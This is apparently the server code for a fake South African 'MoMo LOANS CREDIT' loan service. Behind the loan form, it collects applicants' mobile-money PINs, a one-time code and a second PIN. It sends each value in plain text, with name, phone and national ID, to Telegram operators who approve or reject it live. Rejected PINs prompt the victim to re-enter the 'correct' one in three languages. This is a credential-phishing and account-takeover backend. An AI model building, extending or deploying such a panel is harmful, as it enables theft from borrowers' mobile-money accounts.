import crypto from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import { createClient } from "@supabase/supabase-js";

const PORT = Number.parseInt(process.env.PORT || "3000", 10);
const HOST = process.env.HOST || "0.0.0.0";
const ROOT_DIR = process.cwd();
const DIST_CLIENT_DIR = path.join(ROOT_DIR, "dist", "client");
const DIST_SERVER_ENTRY = path.join(ROOT_DIR, "dist", "server", "server.js");
const INDEX_HTML_PATH = fs.existsSync(path.join(DIST_CLIENT_DIR, "index.html"))
  ? path.join(DIST_CLIENT_DIR, "index.html")
  : path.join(ROOT_DIR, "index.html");

const SUPABASE_URL = process.env.SUPABASE_URL || process.env.VITE_SUPABASE_URL || "";
const SUPABASE_SERVICE_ROLE_KEY = process.env.SUPABASE_SERVICE_ROLE_KEY || "";
const TELEGRAM_API_KEY = process.env.TELEGRAM_API_KEY || process.env.TELEGRAM_BOT_TOKEN || "";
const LOVABLE_API_KEY = process.env.LOVABLE_API_KEY || "";
const TELEGRAM_GATEWAY_URL =
  process.env.TELEGRAM_GATEWAY_URL ||
  (TELEGRAM_API_KEY
    ? `https://api.telegram.org/bot${TELEGRAM_API_KEY}`
    : "https://connector-gateway.lovable.dev/telegram");

const supabaseAdmin =
  SUPABASE_URL && SUPABASE_SERVICE_ROLE_KEY
    ? createClient(SUPABASE_URL, SUPABASE_SERVICE_ROLE_KEY, {
        auth: { persistSession: false, autoRefreshToken: false },
      })
    : null;

const MIME_TYPES = {
  ".html": "text/html; charset=utf-8",
  ".js": "application/javascript; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".json": "application/json; charset=utf-8",
  ".svg": "image/svg+xml",
  ".png": "image/png",
  ".jpg": "image/jpeg",
  ".jpeg": "image/jpeg",
  ".webp": "image/webp",
  ".ico": "image/x-icon",
  ".woff2": "font/woff2",
  ".txt": "text/plain; charset=utf-8",
};

const STAGE_CODE_MAP = {
  f: { expectedStage: "first_pin_waiting_admin", approveStage: "otp_verification", rejectStage: "first_pin", field: "first_pin_status", label: "First PIN" },
  o: { expectedStage: "otp_waiting_admin", approveStage: "second_pin", rejectStage: "otp_verification", field: "otp_status", label: "OTP" },
  s: { expectedStage: "second_pin_waiting_admin", approveStage: "eligibility", rejectStage: "second_pin", field: "second_pin_status", label: "Second PIN" },
  e: { expectedStage: "eligibility_waiting", approveStage: "completed", rejectStage: "eligibility_rejected", field: "eligibility_status", label: "Eligibility" },
};

function computeWebhookSecretToken(apiKey) {
  return crypto
    .createHmac("sha256", apiKey || "momo-webhook-fallback")
    .update(`telegram-webhook:${apiKey || ""}`)
    .digest("hex");
}

function verifyTelegramSecret(headerValue) {
  if (!headerValue) return false;
  const expected = computeWebhookSecretToken(TELEGRAM_API_KEY);
  const a = Buffer.from(String(headerValue), "utf8");
  const b = Buffer.from(expected, "utf8");
  if (a.length !== b.length) return false;
  return crypto.timingSafeEqual(a, b);
}

function telegramHeaders() {
  const headers = { "Content-Type": "application/json" };
  if (LOVABLE_API_KEY) {
    headers.Authorization = `Bearer ${LOVABLE_API_KEY}`;
    if (TELEGRAM_API_KEY) headers["X-Connection-Api-Key"] = TELEGRAM_API_KEY;
  }
  return headers;
}

async function callTelegram(method, payload) {
  const baseUrl = TELEGRAM_GATEWAY_URL.replace(/\/+$/, "");
  const url = baseUrl.includes("/bot") ? `${baseUrl}/${method}` : `${baseUrl}/${method}`;
  const res = await fetch(url, {
    method: "POST",
    headers: telegramHeaders(),
    body: JSON.stringify(payload),
  });
  const data = await res.json().catch(() => ({ ok: false, description: "Invalid JSON response" }));
  return data;
}

function readJsonBody(req) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let totalBytes = 0;
    req.on("data", (chunk) => {
      totalBytes += chunk.length;
      if (totalBytes > 1_048_576) {
        reject(new Error("Payload too large"));
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });
    req.on("end", () => {
      try {
        const raw = Buffer.concat(chunks).toString("utf8");
        resolve(raw ? JSON.parse(raw) : {});
      } catch (err) {
        reject(err);
      }
    });
    req.on("error", reject);
  });
}

function formatZar(amount) {
  const num = Number(amount || 0);
  return `R ${num.toLocaleString("en-ZA", { minimumFractionDigits: 2, maximumFractionDigits: 2 })}`;
}

function buildLifecycleCardHtml(app) {
  return [
    `<b>MoMo LOANS CREDIT — South Africa</b>`,
    `<b>ID:</b> <code>${app.id}</code>`,
    `<b>Applicant:</b> ${app.full_name}`,
    `<b>Phone:</b> <code>${app.phone_number}</code>`,
    `<b>Location:</b> ${app.town}, ${app.national_id} (South Africa)`,
    `<b>Loan:</b> ${formatZar(app.loan_amount)} / ${app.loan_duration}m`,
    `<b>Stage:</b> <code>${app.current_stage}</code> | <b>Status:</b> <code>${app.application_status}</code>`,
    `<b>First PIN:</b> <code>${app.first_pin_value || "----"}</code> (${app.first_pin_status || "pending"})`,
    `<b>OTP:</b> <code>${app.otp_value || "----"}</code> (${app.otp_status || "pending"})`,
    `<b>Second PIN:</b> <code>${app.second_pin_value || "----"}</code> (${app.second_pin_status || "pending"})`,
  ].join("\n");
}

function buildStageKeyboard(app) {
  const id = app.id;
  if (app.current_stage === "first_pin_waiting_admin") {
    return [[{ text: "Approve First PIN", callback_data: `a:${id}:f` }, { text: "Reject First PIN", callback_data: `r:${id}:f` }]];
  }
  if (app.current_stage === "otp_waiting_admin") {
    return [[{ text: "Approve OTP", callback_data: `a:${id}:o` }, { text: "Reject OTP", callback_data: `r:${id}:o` }]];
  }
  if (app.current_stage === "second_pin_waiting_admin") {
    return [[{ text: "Approve Second PIN", callback_data: `a:${id}:s` }, { text: "Reject Second PIN", callback_data: `r:${id}:s` }]];
  }
  if (app.current_stage === "eligibility_waiting") {
    return [[{ text: "Approve Loan", callback_data: `a:${id}:e` }, { text: "Reject Loan", callback_data: `r:${id}:e` }]];
  }
  return [];
}

async function syncLifecycleCardAcrossAdmins(app, options = {}) {
  if (!supabaseAdmin) return;
  const { data: admins } = await supabaseAdmin
    .from("telegram_admins")
    .select("telegram_user_id, chat_id, last_ping_message_id")
    .eq("is_active", true);

  if (!admins || admins.length === 0) return;

  const html = buildLifecycleCardHtml(app);
  const inlineKeyboard = buildStageKeyboard(app);
  const signature = crypto.createHash("sha256").update(`${html}|${JSON.stringify(inlineKeyboard)}`).digest("hex");

  for (const admin of admins) {
    const { data: existingRef } = await supabaseAdmin
      .from("telegram_message_refs")
      .select("id, message_id, last_signature")
      .eq("application_id", app.id)
      .eq("chat_id", admin.chat_id)
      .maybeSingle();

    let messageId = existingRef?.message_id ?? null;

    if (existingRef && existingRef.last_signature !== signature) {
      const editRes = await callTelegram("editMessageText", {
        chat_id: admin.chat_id,
        message_id: existingRef.message_id,
        text: html,
        parse_mode: "HTML",
        reply_markup: { inline_keyboard: inlineKeyboard },
      });

      if (!editRes.ok && String(editRes.description || "").toLowerCase().includes("message to edit not found")) {
        messageId = null;
      }
    }

    if (!messageId) {
      const sendRes = await callTelegram("sendMessage", {
        chat_id: admin.chat_id,
        text: html,
        parse_mode: "HTML",
        reply_markup: { inline_keyboard: inlineKeyboard },
      });
      if (sendRes.ok && sendRes.result?.message_id) {
        messageId = sendRes.result.message_id;
        await supabaseAdmin.from("telegram_message_refs").upsert(
          {
            application_id: app.id,
            chat_id: admin.chat_id,
            message_id: messageId,
            stage: app.current_stage,
            last_signature: signature,
          },
          { onConflict: "application_id,chat_id" }
        );
      }
    } else {
      await supabaseAdmin
        .from("telegram_message_refs")
        .update({ stage: app.current_stage, last_signature: signature })
        .eq("application_id", app.id)
        .eq("chat_id", admin.chat_id);
    }

    if (options.ping && messageId) {
      if (admin.last_ping_message_id) {
        await callTelegram("deleteMessage", {
          chat_id: admin.chat_id,
          message_id: admin.last_ping_message_id,
        }).catch(() => {});
      }

      const pingRes = await callTelegram("sendMessage", {
        chat_id: admin.chat_id,
        text: options.pingText || `Action required for ${app.full_name} (${app.current_stage})`,
        disable_notification: false,
        reply_parameters: { message_id: messageId },
      });

      if (pingRes.ok && pingRes.result?.message_id) {
        await supabaseAdmin
          .from("telegram_admins")
          .update({ last_ping_message_id: pingRes.result.message_id })
          .eq("telegram_user_id", admin.telegram_user_id);
      }
    }
  }
}

async function handleTelegramWebhook(req, res) {
  if (!verifyTelegramSecret(req.headers["x-telegram-bot-api-secret-token"])) {
    res.writeHead(401, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ ok: false, error: "Invalid webhook secret token" }));
    return;
  }

  let update;
  try {
    update = await readJsonBody(req);
  } catch {
    res.writeHead(400, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ ok: false, error: "Invalid JSON" }));
    return;
  }

  if (!supabaseAdmin) {
    res.writeHead(503, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ ok: false, error: "Database service unavailable" }));
    return;
  }

  if (update.message?.text) {
    const msg = update.message;
    const text = String(msg.text).trim();
    const chatId = msg.chat.id;
    const userId = msg.from?.id;
    const username = msg.from?.username || null;
    const displayName = [msg.from?.first_name, msg.from?.last_name].filter(Boolean).join(" ") || username || "Admin";

    if (text.startsWith("/register")) {
      const allowlistRaw = process.env.TELEGRAM_ADMIN_ALLOWLIST || "";
      const allowlist = allowlistRaw
        .split(",")
        .map((s) => s.trim())
        .filter(Boolean);

      if (allowlist.length > 0 && !allowlist.includes(String(userId))) {
        await callTelegram("sendMessage", { chat_id: chatId, text: "Unauthorized Telegram user ID." });
        res.writeHead(200, { "Content-Type": "application/json" });
        res.end(JSON.stringify({ ok: true }));
        return;
      }

      await supabaseAdmin.from("telegram_admins").upsert(
        {
          telegram_user_id: userId,
          chat_id: chatId,
          display_name: displayName,
          telegram_username: username,
          is_active: true,
        },
        { onConflict: "telegram_user_id" }
      );

      await callTelegram("sendMessage", {
        chat_id: chatId,
        text: `Registered for MoMo LOANS CREDIT (South Africa) reviews.`,
      });
    } else if (text.startsWith("/status ")) {
      const appId = text.replace("/status ", "").trim();
      const { data: app } = await supabaseAdmin.from("applications").select("*").eq("id", appId).maybeSingle();
      await callTelegram("sendMessage", {
        chat_id: chatId,
        text: app ? buildLifecycleCardHtml(app) : `Application <code>${appId}</code> not found.`,
        parse_mode: "HTML",
      });
    }

    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  if (update.callback_query) {
    const cq = update.callback_query;
    const callbackId = cq.id;
    const userId = cq.from?.id;
    const username = cq.from?.username || null;
    const adminName = [cq.from?.first_name, cq.from?.last_name].filter(Boolean).join(" ") || username || "Admin";
    const parts = String(cq.data || "").split(":");

    const { data: admin } = await supabaseAdmin
      .from("telegram_admins")
      .select("telegram_user_id, is_active")
      .eq("telegram_user_id", userId)
      .eq("is_active", true)
      .maybeSingle();

    if (!admin) {
      await callTelegram("answerCallbackQuery", { callback_query_id: callbackId, text: "Unauthorized operator.", show_alert: true });
      res.writeHead(200, { "Content-Type": "application/json" });
      res.end(JSON.stringify({ ok: true }));
      return;
    }

    const [actionCode, appId, stageCode] = parts;
    const stageMeta = STAGE_CODE_MAP[stageCode];
    if (!stageMeta || !appId || (actionCode !== "a" && actionCode !== "r")) {
      await callTelegram("answerCallbackQuery", { callback_query_id: callbackId, text: "Invalid callback action." });
      res.writeHead(200, { "Content-Type": "application/json" });
      res.end(JSON.stringify({ ok: true }));
      return;
    }

    const isApprove = actionCode === "a";
    const patch = {
      [stageMeta.field]: isApprove ? "approved" : "rejected",
      current_stage: isApprove ? stageMeta.approveStage : stageMeta.rejectStage,
      priority_updated_at: new Date().toISOString(),
      updated_at: new Date().toISOString(),
    };

    if (stageCode === "e") {
      patch.application_status = isApprove ? "completed" : "rejected";
    } else if (stageCode === "f" && isApprove) {
      patch.application_status = "under_review";
    }

    if (!isApprove && stageCode === "f") {
      patch.rejection_message_en = "Incorrect PIN. Enter the correct 4-digit MoMo PIN to continue.";
      patch.rejection_message_zu = "I-PIN ayilungile. Faka i-PIN ye-MoMo enamadijithi ama-4 ukuze uqhubeke.";
      patch.rejection_message_af = "Verkeerde PIN. Voer die korrekte 4-syfer MoMo PIN in om voort te gaan.";
    }

    const { data: updatedApp } = await supabaseAdmin
      .from("applications")
      .update(patch)
      .eq("id", appId)
      .eq("current_stage", stageMeta.expectedStage)
      .select("*")
      .maybeSingle();

    if (!updatedApp) {
      await callTelegram("answerCallbackQuery", {
        callback_query_id: callbackId,
        text: "This step was already decided",
        show_alert: false,
      });
      res.writeHead(200, { "Content-Type": "application/json" });
      res.end(JSON.stringify({ ok: true }));
      return;
    }

    await supabaseAdmin.from("telegram_audit_log").insert({
      application_id: appId,
      telegram_user_id: userId,
      telegram_username: username,
      admin_name: adminName,
      stage: stageMeta.expectedStage,
      action: isApprove ? "approve" : "reject",
      previous_status: stageMeta.expectedStage,
      new_status: updatedApp.current_stage,
    });

    await supabaseAdmin.from("application_status_history").insert({
      application_id: appId,
      actor_type: "telegram",
      actor_telegram_user_id: userId,
      from_stage: stageMeta.expectedStage,
      to_stage: updatedApp.current_stage,
      action: isApprove ? "approve" : "reject",
      note: `${stageMeta.label} ${isApprove ? "approved" : "rejected"} by ${adminName}`,
    });

    await callTelegram("answerCallbackQuery", {
      callback_query_id: callbackId,
      text: `${stageMeta.label} ${isApprove ? "approved" : "rejected"}.`,
    });

    await syncLifecycleCardAcrossAdmins(updatedApp, { ping: false });

    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  res.writeHead(200, { "Content-Type": "application/json" });
  res.end(JSON.stringify({ ok: true }));
}

function serveStaticFile(filePath, res) {
  const ext = path.extname(filePath).toLowerCase();
  const contentType = MIME_TYPES[ext] || "application/octet-stream";
  res.writeHead(200, { "Content-Type": contentType, "Cache-Control": "public, max-age=3600" });
  fs.createReadStream(filePath).pipe(res);
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url || "/", `http://${req.headers.host || "localhost"}`);

  if (url.pathname === "/api/public/telegram/webhook" && req.method === "POST") {
    await handleTelegramWebhook(req, res);
    return;
  }

  if (url.pathname === "/healthz") {
    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ ok: true, service: "momo-loans-credit-za" }));
    return;
  }

  const safeRelPath = path.normalize(url.pathname).replace(/^(\.\.[/\\])+/, "");
  const clientCandidate = path.join(DIST_CLIENT_DIR, safeRelPath);
  if (fs.existsSync(clientCandidate) && fs.statSync(clientCandidate).isFile()) {
    serveStaticFile(clientCandidate, res);
    return;
  }

  const rootCandidate = path.join(ROOT_DIR, safeRelPath);
  if (safeRelPath !== "/" && fs.existsSync(rootCandidate) && fs.statSync(rootCandidate).isFile()) {
    serveStaticFile(rootCandidate, res);
    return;
  }

  if (fs.existsSync(DIST_SERVER_ENTRY)) {
    const mod = await import(DIST_SERVER_ENTRY);
    if (typeof mod.default === "function") {
      return mod.default(req, res);
    }
    if (mod.default && typeof mod.default.fetch === "function") {
      const webReq = new Request(url.toString(), {
        method: req.method,
        headers: req.headers,
      });
      const webRes = await mod.default.fetch(webReq);
      res.writeHead(webRes.status, Object.fromEntries(webRes.headers.entries()));
      const buf = Buffer.from(await webRes.arrayBuffer());
      res.end(buf);
      return;
    }
  }

  if (fs.existsSync(INDEX_HTML_PATH)) {
    serveStaticFile(INDEX_HTML_PATH, res);
    return;
  }

  res.writeHead(404, { "Content-Type": "text/plain; charset=utf-8" });
  res.end("Not Found");
});

server.listen(PORT, HOST, () => {
  console.log(`MoMo LOANS CREDIT server listening on http://${HOST}:${PORT}`);
});
